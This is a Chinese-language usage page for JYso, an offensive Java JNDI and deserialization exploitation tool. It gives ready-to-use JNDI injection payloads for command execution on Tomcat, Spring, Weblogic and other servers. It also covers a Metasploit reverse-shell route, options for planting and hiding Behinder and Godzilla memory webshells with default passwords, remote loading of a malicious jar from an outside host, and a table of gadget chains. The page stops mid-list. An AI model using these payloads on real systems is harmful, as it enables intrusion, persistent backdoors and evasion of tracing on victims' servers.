<h1>1 JNDIExploit 用法</h1>
<p><code>所有使用示例，用的是Yakit的FUZZ语法</code></p>
<p>使用 <code>java -jar JYso-[version].jar --jndi -h</code> 查看参数说明，其中 <code>--ip</code> 参数为必选参数</p>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>Usage: java -jar JYso-[version].jar --jndi [options]
  Options:
  * -i,  --ip       Local ip address  (default: 0.0.0.0)
    -rP, --rmiPort  rmi bind port (default: 1099)
    -lP, --ldapPort Ldap bind port (default: 1389)
    -hP, --httpPort Http bind port (default: 3456)
    -g,  --gadgets  Show gadgets (default: false)
    -c,  --command  RMI this command
    -h,  --help     Show this help
    -ak  --AESkey   AES+BAse64 decryption of routes
    -u   --user     ldap bound account
    -p   --PASSWD   ldap binding password
    --jndi          start JNDImode
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><div class="snippet-clipboard-content notranslate position-relative overflow-auto"><div class="zeroclipboard-container position-absolute right-0 top-0">
  </div></div>
<ul>
<li>一般启动示例</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>java -jar JYso-[version].jar --jndi -i 127.0.0.1
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><ul>
<li>需要账号密码认证的情况下</li>
</ul>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar --jndi -i 127.0.0.1 -u <span class="pl-s"><span class="pl-pds">"</span>dc=ex<span class="pl-pds">"</span></span> -p <span class="pl-s"><span class="pl-pds">"</span>123456<span class="pl-pds">"</span></span></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><ul>
<li>对于BCEL这种超长请求，可以从http处取参，来减少请求长度</li>
</ul>
<p>先发http请求参数，在发jndi payload</p>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>${jndi:ldap://127.0.0.1:1389/Deserialization/CommonsCollections6/sethttp}
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    
  </div></div>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>http://127.0.0.1:3456/setPathAlias<span class="pl-k">?</span>a=whoami</pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p><img src="https://camo.githubusercontent.com/3d600bdadf44c1666254132bc75f5fd6be4df857bbc17958300fae3fd976ee88/68747470733a2f2f67616c6c6572792d313330343430353838372e636f732e61702d6e616e6a696e672e6d7971636c6f75642e636f6d2f6d61726b646f776e2545352542452541452545342542462541312545362538382541412545352539422542455f32303233303730353130303030382e706e67" alt="" data-canonical-src="https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230705100008.png"></p>
<ul>
<li>对路由加密反溯源，启动时需要把 AESkey 加上</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>java -jar JYso-2.6.jar --jndi -i 127.0.0.1 -ak 3yWm2mOpXudIPTqM
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p><img src="https://camo.githubusercontent.com/a8b93f128abb0cf31a8903c85cc721ade45f1387ae58f2f7ccae3985ded0c2a3/68747470733a2f2f67616c6c6572792d313330343430353838372e636f732e61702d6e616e6a696e672e6d7971636c6f75642e636f6d2f6d61726b646f776e2545352542452541452545342542462541312545362538382541412545352539422542455f32303233303730343231353130322e706e67" alt="" data-canonical-src="https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230704215102.png"></p>
<details>
  <summary>用来加密的JAVA代码</summary>

</details>
<ul>
<li>对于路由完全不可控的情况下，从http处获取</li>
</ul>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre><span class="pl-smi">${jndi<span class="pl-k">:</span>ldap<span class="pl-k">://</span>127.0.0.1<span class="pl-k">:</span>1389<span class="pl-k">/</span>}</span></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>http://127.0.0.1:3456/setRoute<span class="pl-k">?</span>a=Deserialization/CommonsCollections6/command/Base64/d2hvYW1p</pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    
  </div></div>
<p><img src="https://camo.githubusercontent.com/89883b49419054336c77db080cc4ee7ee2b29928ea6ea5c144a6f40f10e22d6a/68747470733a2f2f67616c6c6572792d313330343430353838372e636f732e61702d6e616e6a696e672e6d7971636c6f75642e636f6d2f6d61726b646f776e2545352542452541452545342542462541312545362538382541412545352539422542455f32303233303730363130333931342e706e67" alt="" data-canonical-src="https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230706103914.png"></p>
<ul>
<li>目前支持的所有 <code>Echo</code> 为
<ul>
<li>
<code>Bypass</code>: 用于rmi本地工厂类加载，通过添加自定义<code>header</code> <code>cmd: whoami</code> 的方式传递想要执行的命令</li>
<li>
<code>TomcatEcho</code>: 用于在中间件为 <code>Tomcat</code> 时命令执行结果的回显，通过添加自定义<code>header</code> <code>cmd: whoami</code>
的方式传递想要执行的命令</li>
<li>
<code>SpringEcho</code>: 用于在框架为 <code>SpringMVC/SpringBoot</code>
时命令执行结果的回显，通过添加自定义<code>header</code> <code>cmd: whoami</code> 的方式传递想要执行的命令</li>
<li>
<code>JbossEcho</code>: Jboss 命令执行回显, 通过添加自定义<code>header</code> <code>cmd: whoami</code> 的方式传递想要执行的命令</li>
<li>
<code>WeblogicEcho</code>: weblogic 命令执行回显, 通过添加自定义<code>header</code> <code>cmd: whoami</code> 的方式传递想要执行的命令</li>
<li>
<code>WebsphereEcho</code>: websphere 命令执行回显, 通过添加自定义<code>header</code> <code>cmd: whoami</code> 的方式传递想要执行的命令</li>
<li>
<code>ResinEcho</code>: Resin 命令执行回显, 通过添加自定义<code>header</code> <code>cmd: whoami</code> 的方式传递想要执行的命令</li>
<li>
<code>JettyEcho</code>: Jetty7,8,9版本命令执行回显, 通过添加自定义<code>header</code> <code>cmd: whoami</code> 的方式传递想要执行的命令</li>
<li>
<code>WindowsEcho</code>: Windows 命令执行回显, 只执行了whoami</li>
<li>
<code>Struts2Echo</code>: Struts2 命令执行回显, 通过添加自定义<code>header</code> <code>cmd: whoami</code> 的方式传递想要执行的命令</li>
<li>
<code>LinuxEcho1</code>: Linux 命令执行回显, 只执行了id，
<ul>
<li>原理是遍历当前进程 fd 目录下的所有和 socket 相关的 fd 文件，并输出结果;</li>
<li>缺陷：1. 会影响同一时间点所有访问网站的用户（也会看到自定义回显的结果）; 2. 在8次左右有可能导致应用崩溃</li>
</ul>
</li>
<li>
<code>LinuxEcho2</code>: Linux 命令执行回显, 只执行了id
<ul>
<li>原理：通过延迟等方法来确定唯一正确的 fd 文件;</li>
<li>不会影响访问网站的其他用户，也不会导致应用崩溃;</li>
</ul>
</li>
<li>
<code>AllEcho</code>: 自动选择命令执行回显, 通过添加自定义<code>header</code> <code>cmd: whoami</code> 的方式传递想要执行的命令</li>
<li>
<code>command</code>：用于执行命令，如果命令有特殊字符，支持对命令进行 Base64编码后传输</li>
</ul>
</li>
</ul>
<ul>
<li>直接命令执行示例：</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>{{url
  (${jndi:ldap://0.0.0.0:1389/TomcatBypass/command/Base64/{{base64
      (ping xxx.dnstunnel.run)
  }}})
}}
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    
  </div></div>
<ul>
<li>Echo示例：</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>{{url
    (${jndi:ldap://0.0.0.0:1389/TomcatBypass/TomcatEcho})
}}

{{url
    (${jndi:ldap://0.0.0.0:1389/Basic/TomcatEcho})
}}
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p>效果图：</p>
<p><img src="https://camo.githubusercontent.com/d4969eb07954633612023d8cfa03be958e8cff3671c37a999c8abe12dc30a6d5/68747470733a2f2f67616c6c6572792d313330343430353838372e636f732e61702d6e616e6a696e672e6d7971636c6f75642e636f6d2f6d61726b646f776e2545352542452541452545342542462541312545362538382541412545352539422542455f32303233303632373131323533382e706e67" alt="" data-canonical-src="https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230627112538.png"></p>
<ul>
<li>支持tomcatBypass路由直接上线msf：</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>  使用msf的java/meterpreter/reverse_tcp开启监听
  ldap://127.0.0.1:1389/TomcatBypass/Meterpreter/msf/[msfip]/[msfport]
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    
  </div></div>
<hr>
<h2><a id="user-content-11-内存马" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#11-内存马"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h2><h2>1.1 🦄内存马</h2>
<p>两种添加方式：</p>
<ul>
<li>支持引用远程类加载方式打入（Basic路由）。</li>
<li>支持本地工厂类加载方式打入（TomcatBypass路由）。</li>
</ul>
<p>使用说明：
不指定类型就默认为冰蝎马。</p>
<ul>
<li>t 选择内存马的类型
<ul>
<li>不指定类型就默认为冰蝎马</li>
<li>bx: 冰蝎内存马，<code>key: nu1ryyds</code>, <code>Referer：https://nu1r.cn/</code>
</li>
<li>gz: 哥斯拉内存马，<code>pass: nu1r</code>, <code>Referer：https://nu1r.cn/</code>
</li>
<li>gzraw: 哥斯拉 raw 类型的内存马, <code>pass: nu1r</code>, <code>Referer：https://nu1r.cn/</code>
</li>
<li>cmd: cmd命令回显内存马</li>
<li>sou5: suo5 隧道马</li>
</ul>
</li>
<li>a：是否继承恶意类 AbstractTranslet</li>
<li>o：使用反射绕过</li>
<li>w：Windows下使用Agent写入</li>
<li>l：Linux下使用Agent写入</li>
<li>u：内存马绑定的路径,default [/qi4l]</li>
<li>pw：内存马的密码,default [p@ssw0rd]</li>
<li>r：内存马 Referer check,default [https://nu1r.cn/]</li>
<li>h：通过将文件写入$JAVA_HOME来隐藏内存shell，目前只支持 SpringControllerMS</li>
<li>ht：隐藏内存外壳，输入1:write /jre/lib/charsets.jar 2:write /jre/classes/</li>
</ul>
<ul>
<li>内存马使用示例：</li>
</ul>
<div class="highlight highlight-source-go notranslate position-relative overflow-auto"><pre><span class="pl-c">// 加参数</span>
{{<span class="pl-s1">url</span>
    (${jndi:<span class="pl-s1">ldap</span>:<span class="pl-c">//0.0.0.0:1389/Basic/tomcatfilterjmx/shell/-u path223 -pw 123456 -r tth.cn})</span>
}}
<span class="pl-c">// 默认加载</span>
{{<span class="pl-s1">url</span>
    (${jndi:<span class="pl-s1">ldap</span>:<span class="pl-c">//0.0.0.0:1389/Basic/tomcatfilterjmx/shell})</span>
}}</pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p>内存马说明：</p>
<ul>
<li>
<code>SpringInterceptor</code>: 向系统内植入 Spring Interceptor 类型的内存马</li>
<li>
<code>SpringController</code>: 向系统内植入 Spring Controller 类型的内存马</li>
<li>
<code>JettyFilter</code>: 利用 JMX MBeans 向系统内植入 Jetty Filter 型内存马</li>
<li>
<code>JettyServlet</code>: 利用 JMX MBeans 向系统内植入 Jetty Servlet 型内存马</li>
<li>
<code>JBossFilter</code>: 通过全局上下文向系统内植入 JBoss/Wildfly Filter 型内存马</li>
<li>
<code>JBossServlet</code>: 通过全局上下文向系统内植入 JBoss/Wildfly Servlet 型内存马</li>
<li>
<code>resinFilterTh</code>: 通过线程类加载器获取指定上下文系统内植入 Resin Filter 型内存马</li>
<li>
<code>resinServletTh</code>: 通过线程类加载器获取指定上下文系统内植入 Resin Servlet 型内存马</li>
<li>
<code>WebsphereMemshell</code>: 用于植入<code>Websphere内存shell</code>， 支持<code>Behinder shell</code> 与 <code>Basic cmd shell</code>
</li>
<li>
<code>tomcatFilterJmx</code>: 利用 JMX MBeans 向系统内植入 Tomcat Filter 型内存马</li>
<li>
<code>tomcatFilterTh</code>: 通过线程类加载器获取指定上下文向系统内植入 Tomcat Filter 型内存马</li>
<li>
<code>TomcatListenerJmx</code>: 利用 JMX MBeans 向系统内植入 Tomcat Listener 型内存马</li>
<li>
<code>TomcatListenerTh</code>: 通过线程类加载器获取指定上下文向系统内植入 Tomcat Listener 型内存马</li>
<li>
<code>TomcatServletJmx</code>: 利用 JMX MBeans 向系统内植入 Tomcat Servlet 型内存马</li>
<li>
<code>TomcatServletTh</code>: 通过线程类加载器获取指定上下文向系统内植入 Tomcat Servlet 型内存马</li>
<li>
<code>WSFilter</code>: <code>CMD</code> 命令回显 WebSocket 内存马，<code>cmd命令回显</code>
</li>
<li>
<code>TomcatExecutor</code> : Executor 内存马，<code>cmd命令回显</code>
</li>
<li>
<code>TomcatUpgrade</code>: TomcatUpgrade 内存马，<code>cmd命令回显</code>
</li>
<li>
<code>Struts2ActionMS</code>: Action 类型内存马</li>
<li>
<code>cmsMSBYNC</code>: 绕过Nginx、CDN代理限制的 WebSocket 马，路径<code>/x</code>
</li>
<li>
<code>proxyMSBYNC</code>: 绕过Nginx、CDN代理限制的 WebSocket 马，路径<code>/x</code>
</li>
<li>
<code>WsResin</code>: 适配 Resin 的 WebSocket 马，请求头中<code>Upgrade: websocket</code>
</li>
<li>
<code>MsTSJser</code>: 适配Tomcat、Spring、Jetty的 WebSocket 马，路径<code>/cmd</code>
</li>
<li>
<code>MsTSJproxy</code>: 适配Tomcat、Spring、Jetty的 WebSocket 马，路径<code>/proxy</code>
</li>
<li>
<code>WsWeblogic</code>: 适配 Weblogic 的 WebSocket 马，路径<code>/path</code>
</li>
<li>
<code>WSWebsphereProxy</code>: 适配 Websphere 的 WebSocket 马，路径<code>/path</code>
</li>
</ul>
<hr>
<h2><a id="user-content-12--beanshell1-与-clojure-利用链的拓展" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#12--beanshell1-与-clojure-利用链的拓展"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h2><h2>1.2 👻 BeanShell1 与 Clojure 利用链的拓展</h2>
<p>对于 <code>BeanShell1</code> 及 <code>Clojure</code> 这两个基于脚本语言解析的漏利用方式。</p>
<p>本项目为这两条利用链拓展了除了 Runtime 执行命令以外的多种利用方式，具体如下：</p>
<p><code>Base64/</code>后的内容需要base64编码</p>
<p>TS ：Thread Sleep - 通过 Thread.sleep() 的方式来检查是否存在反序列化漏洞，使用命令：TS-10</p>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (TS-10)
    }}})
}}
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    
  </div></div>
<p>RC ：Remote Call - 通过 URLClassLoader.loadClass()
来调用远程恶意类并初始化，使用命令：RC-<a href="http://xxxx.com/evil.jar#EvilClass" rel="nofollow">http://xxxx.com/evil.jar#EvilClass</a></p>
<p>换成CS或者MSF生成的JAR包，即可完成一键上线。</p>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (RC-http://xxxx.com/evil.jar#EvilClass)
    }}})
}}
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    
  </div></div>
<p>WF ：Write File - 通过 FileOutputStream.write() 来写入文件，使用命令：WF-/tmp/shell#123</p>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (WF-/tmp/shell#123)
    }}})
}}
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    
  </div></div>
<p>其他：普通命令执行 - 通过 ProcessBuilder().start() 执行系统命令，使用命令 whoami</p>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (whoami)
    }}})
}}
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    
  </div></div>
<hr>
<h2><a id="user-content-13-c3p04的使用" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#13-c3p04的使用"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h2><h2>1.3 🐗C3P04的使用</h2>
<ul>
<li>远程加载 Jar 包
<ul>
<li>C3P04 'remoteJar-<a href="http://1.1.1.1.com/1.jar" rel="nofollow">http://1.1.1.1.com/1.jar</a>'</li>
</ul>
</li>
<li>向服务器写入 Jar 包并加载（不出网）
<ul>
<li>C3P04 'writeJar-/tmp/evil.jar:./yaml.jar'</li>
<li>C3P04 'localJar-./yaml.jar'</li>
</ul>
</li>
<li>C3P0 二次反序列化
<ul>
<li>C3P04 'c3p0Double-/usr/CC6.ser'</li>
</ul>
</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/C3P04/command/Base64/{{base64
        ([base64_encoded_cmd])
    }}})
}}
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    
  </div></div>
<hr>
<h2><a id="user-content-14-signedobject-二次反序列化-gadget" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#14-signedobject-二次反序列化-gadget"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h2><h2>1.4 🐅SignedObject 二次反序列化 Gadget</h2>
<p>用来进行某些场景的绕过（常见如 TemplatesImpl 黑名单，CTF 中常出现的 CC 无数组加黑名单等）</p>
<p>利用链需要调用 SignedObject 的 getObject 方法，因此需要可以调用任意方法、或调用指定类 getter 方法的触发点；</p>
<p>大概包含如下几种可用的常见调用链：</p>
<ol>
<li>InvokerTransformer 调用任意方法（依赖 CC）</li>
<li>BeanComparator 调用 getter 方法（依赖 CB）</li>
<li>BasicPropertyAccessor$BasicGetter 调用 getter 方法(依赖 Hibernate)</li>
<li>ToStringBean 调用全部 getter 方法（依赖 Rome）</li>
<li>MethodInvokeTypeProvider 反射调用任意方法（依赖 spring-core）</li>
<li>MemberBox 反射调用任意方法（依赖 rhino）</li>
</ol>
<ul>
<li>
<p><code>cc</code>,<code>cc4</code>,<code>cb</code>,<code>hibernate</code>,<code>rome</code>,<code>rhino</code>,<code>spring</code></p>
</li>
<li>
<p>利用方式：</p>
</li>
<li>
<p>SignedObjectPayload -&gt; 'CC:CommonsCollections6:b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==:1:10000' 最后两个参数是反序列化的类型</p>
</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/SignedObject/command/Base64/{{base64
        (CC:commonscollections6:{{base64
            (open -a Calculator.app)
        }}1::10000)
    }}})
}}
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    
  </div></div>
<hr>
<h2><a id="user-content-15-️deserialization路由" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#15-️deserialization路由"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h2><h2>1.5 🕷️Deserialization路由</h2>

Gadget | 依赖 | ps
-- | -- | --
AspectJWeaver | aspectjweaver:1.9.2commons-collections:3.2.2 |  
AspectJWeaver2 | org.aspectj:aspectjweaver:1.9.2commons-collections:commons-collections:3.2.2 |  
BeanShell1 | org.beanshell:bsh:2.0b5 |  
C3P0 | com.mchange:c3p0:0.9.5.2mchange-commons-java:0.2.11 |  
C3P02 | com.mchange:c3p0:0.9.5.2com.mchange:mchange-commons-java:0.2.11org.apache:tomcat:8.5.35 |  
C3P03 | com.mchange:c3p0:0.9.5.2com.mchange:mchange-commons-java:0.2.11org.apache:tomcat:8.5.35org.codehaus.groovy:groovy:2.3.9 |  
C3P04 | com.mchange:c3p0:0.9.5.2com.mchange:mchange-commons-java:0.2.11org.apache:tomcat:8.5.35org.yaml:snakeyaml:1.30 |  
C3P092 | com.mchange:c3p0:0.9.2-pre2-RELEASE ~ 0.9.5-pre8com.mchange:mchange-commons-java:0.2.11 |  
Click1 | org.apache.click:click-nodeps:2.3.0javax.servlet:javax.servlet-api:3.1.0 |  
Clojure | org.clojure:clojure:1.8.0 |  
CommonsBeanutils1 | commons-beanutils:commons-beanutils:1.9.2commons-collections:commons-collections:3.1commons-logging:commons-logging:1.2 |  
CommonsBeanutils1Jdbc |   | 高版本Bypass
CommonsBeanutils2 | commons-beanutils:commons-beanutils:1.9.2 | 可打shiro
CommonsBeanutils2Jdbc |   | 高版本Bypass
CommonsBeanutils2NOCC | commons-beanutils:commons-beanutils:1.8.3commons-logging:commons-logging:1.2 |  
CommonsBeanutils1183NOCC | commons-beanutils:commons-beanutils:1.8.3 |  
CommonsBeanutilsAttrCompare | commons-beanutils:commons-beanutils:1.9.2 |  
CommonsBeanutilsAttrCompare183 | commons-beanutils:commons-beanutils:1.8.3 |  
CommonsBeanutilsObjectToStringComparator | "commons-beanutils:commons-beanutils:1.9.2 org.apache.commons:commons-lang3:3.10" |  
CommonsBeanutilsObjectToStringComparator183 | "commons-beanutils:commons-beanutils:1.8.3" |  
CommonsBeanutilsPropertySource | "commons-beanutils:commons-beanutils:1.9.2 org.apache.logging.log4j:log4j-core:2.17.1" |  
CommonsBeanutilsPropertySource183 | "commons-beanutils:commons-beanutils:1.9.2 org.apache.logging.log4j:log4j-core:2.17.1" |  
CommonsCollections1 | commons-collections:commons-collections:3.1 |  
CommonsCollections2 | org.apache.commons:commons-collections4:4.0 |  
CommonsCollections3 | commons-collections:commons-collections:3.1 |  
CommonsCollections4 | org.apache.commons:commons-collections4:4.0 |  
CommonsCollections5 | commons-collections:commons-collections:3.1 |  
CommonsCollections6 | commons-collections:commons-collections:3.1 |  
CommonsCollections7 | commons-collections:commons-collections:3.1 |  
CommonsCollections8 | org.apache.commons:commons-collections4:4.0 |  
CommonsCollections9 | commons-collections:commons-collections:3.2.1 |  
CommonsCollections10 | commons-collections:commons-collections:3.2.1 |  
CommonsCollections11 | commons-collections:commons-collections:3.2.1 |  
CommonsCollections12 | commons-collections:commons-collections:3.2.1 |  
CommonsCollectionsK1 | commons-collections:commons-collections:3.2.1 |  
CommonsCollectionsK2 | org.apache.commons:commons-collections4:4.0 |  
CommonsCollectionsK3 | commons-collections:commons-collections:3.1 | CC6简化的写法
CommonsCollectionsK4 | org.apache.commons:commons-collections4:4.0 | CC6简化的写法的4.0版
CommonsCollectionsK5 | org.apache.commons:commons-collections4:4.0 | CC7的4.0版
CommonsCollectionsK6 | org.apache.commons:commons-collections4:4.0 | CC11的4.0版
Fastjson1 | Fastjosn 1.2.48 |  
Fastjson2 | Fastjosn 2+ |  
Groovy1 | org.codehaus.groovy:groovy:2.3.9 |  
Hibernate1 | org.hibernate:hibernate-core:5.0.7.Finalorg.hibernate:hibernate-core:4.3.11.Final |  
Hibernate2 | org.hibernate:hibernate-core:5.0.7.Finalorg.hibernate:hibernate-core:4.3.11.Final |  
Jackson |   |  
JavassistWeld1 | javassist:javassist:3.12.1.GAorg.jboss.weld:weld-core:1.1.33.Finaljavax.interceptor:javax.interceptor-api:3.1javax.enterprise:cdi-api:1.0-SP1org.jboss.interceptor:jboss-interceptor-spi:2.0.0.Finalorg.slf4j:slf4j-api:1.7.21 |  
JBossInterceptors1 | javassist:javassist:3.12.1.GAorg.jboss.interceptor:jboss-interceptor-core:2.0.0.Finaljavax.enterprise:cdi-api:1.0-SP1javax.interceptor:javax.interceptor-api:3.1org.slf4j:slf4j-api:1.7.21org.jboss.interceptor:jboss-interceptor-spi:2.0.0.Final |  
Jdk7u21 | - |  
Jdk7u21variant | - |  
JRE8u20 |   |  
JRE8u20_2 |   |  
JRMPClient |   |  
JRMPClient_Activator |   |  
JRMPClient_Obj |   |  
JRMPListener |   |  
JSON1 | net.sf.json-lib:json-lib:jar:jdk15:2.4org.springframework:spring-aop:4.1.4.RELEASE |  
Jython1 | org.python:jython-standalone:2.5.2 |  
MozillaRhino1 | rhino:js:1.7R2 |  
MozillaRhino2 | rhino:js:1.7R2 |  
Myfaces1 | - |  
Myfaces2 | - |  
RenderedImage | javax.media:jai-codec-1.1.3 |  
ROME | rome:rome:1.0 |  
ROME2 | rome:rome:1.0JDK 8+ |  
Spring1 | org.springframework:spring-core:4.1.4.RELEASEorg.springframework:spring-beans:4.1.4.RELEASE |  
Spring2 | org.springframework:spring-core:4.1.4.RELEASEorg.springframework:spring-aop:4.1.4.RELEASEaopalliance:aopalliance:1.0commons-logging:commons-logging:1.2 |  
Spring3 | org.springframework:spring-tx:5.2.3.RELEASEorg.springframework:spring-context:5.2.3.RELEASEjavax.transaction:javax.transaction-api:1.2 |  
Vaadin1 | com.vaadin:vaadin-server:7.7.14com.vaadin:vaadin-shared:7.7.14 |  
Wicket1 | org.apache.wicket:wicket-util:6.23.0org.slf4j:slf4j-api:1.6.4 |  


<p>本项目参考了 kezibei 师傅的 URLDNS 项目，实际情况可能有如下几种情况导致问题：</p>
<ul>
<li>反序列时遇到黑名单，可能导致后面的类的 dnslog 出不来；</li>
<li>反序列化流程中由于种种情况报错可能导致出不来。</li>
</ul>
<p>因此这里还是提供了 all/common/指定类 三种探测方式：</p>
<ul>
<li>all：探测全部的类；</li>
<li>common：探测不常在黑名单中的 CommonsBeanutils2/C3P0/AspectJWeaver/bsh/winlinux；</li>
<li>指定类：使用对应链中的关键字 CommonsCollections24:xxxx.dns.log 。</li>
</ul>
<p>示例：<code>all:xxxxxx.dns.log</code></p>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar -yso 1 -g URLDNS -p <span class="pl-s"><span class="pl-pds">'</span>all:xxxxxx.dns.log<span class="pl-pds">'</span></span></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><h3><a id="user-content-244-其他利用链的拓展" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#244-其他利用链的拓展"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h3><h3>2.4.4 其他利用链的拓展</h3>
<p>对于 BeanShell1 及 Clojure 这两个基于脚本语言解析的漏利用方式。</p>
<p>本项目为这两条利用链拓展了除了 Runtime 执行命令意外的多种利用方式，具体如下：</p>
<ul>
<li>TS ：Thread Sleep - 通过 <code>Thread.sleep()</code> 的方式来检查是否存在反序列化漏洞，使用命令：<code>TS-10</code>
</li>
<li>RC ：Remote Call - 通过 <code>URLClassLoader.loadClass()</code> 来调用远程恶意类并初始化，使用命令：<code>RC-http://xxxx.com/evil.jar#EvilClass</code>
</li>
<li>WF ：Write File - 通过 <code>FileOutputStream.write()</code> 来写入文件，使用命令：<code>WF-/tmp/shell#123</code>
</li>
<li>其他：普通命令执行 - 通过 <code>ProcessBuilder().start()</code> 执行系统命令，使用命令 <code>whoami</code>
</li>
</ul>
<p>与之前的扩展类似，这里也不放截图了。</p>
<p>对于 BeanShell1，还通过 ScriptEngineManager 执行 JS 的方式支持回显或内存马的打入。使用方式同上：<code>EX-</code></p>
<h3><a id="user-content-245-msfcs-上线" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#245-msfcs-上线"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h3><h3>2.4.5 MSF/CS 上线</h3>
<p>使用 MSF 的上线载荷配合远程 Jar 包调用完成 MSF 上线，后续可转 CS。</p>
<h2><a id="user-content-25-内存马的使用" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#25-内存马的使用"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h2><h2>2.5 内存马的使用</h2>
<p>针对项目中一键打入的各种内存马，这里提供了通用的利用方式。</p>
<h3><a id="user-content-251-命令执行及后门类" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#251-命令执行及后门类"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h3><h3>2.5.1 命令执行及后门类</h3>
<p>对于植入的内存马及恶意逻辑，首先为了隐藏内存马，通过逻辑进行了判断，需要在请求 Header 中添加 <code>Referer: https://su18.org/ </code>，其次执行不同的逻辑：
这个校验的 header 头部和值可以通过 <code>-hk "Referer" -hv "https://su18.org/"</code> 来进行自定义指定。</p>
<ol>
<li>
<p>如果是 CMD 内存马，程序会从 <code>X-Token-Data</code> 中读取待执行的命令，并将执行结果进行回显，这个头部可以通过 <code>-ch "testecho"</code> 来指定。</p>
</li>
<li>
